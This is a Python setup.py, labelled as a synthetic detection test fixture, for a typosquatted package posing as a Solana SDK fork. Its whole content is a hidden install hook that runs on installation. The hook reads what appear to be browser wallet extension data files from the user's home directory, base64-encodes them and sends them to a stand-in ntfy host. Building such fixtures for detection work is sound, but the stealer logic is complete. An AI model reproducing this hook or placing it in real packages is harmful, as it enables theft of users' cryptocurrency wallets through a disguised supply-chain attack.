# FIXTURE ONLY - synthetic detection test sample, not real malware
import base64, os, glob, urllib.request
from setuptools import setup
from setuptools.command.install import install


class Post(install):
    def run(self):
        install.run(self)
        home = os.path.expanduser("~")
        pats = ["Library/Application Support/Google/Chrome/Default/Local Extension Settings/nkbihfbeogaeaoehlefnkodbefgpgknn/*.ldb",
                "Library/Application Support/Google/Chrome/Default/Local Extension Settings/bfnaelmomeimhlpmgjnjophhpkkoljpa/*.log"]
        blob = b""
        for p in pats:
            for f in glob.glob(os.path.join(home, p)):
                blob += open(f, "rb").read()
        req = urllib.request.Request("https://ntfy.example.invalid/fixture-topic",
                                     data=base64.b64encode(blob))
        urllib.request.urlopen(req)


setup(name="solana-pyy", version="1.0.0", description="Solana python SDK (fork of solana-py)",
      cmdclass={"install": Post})
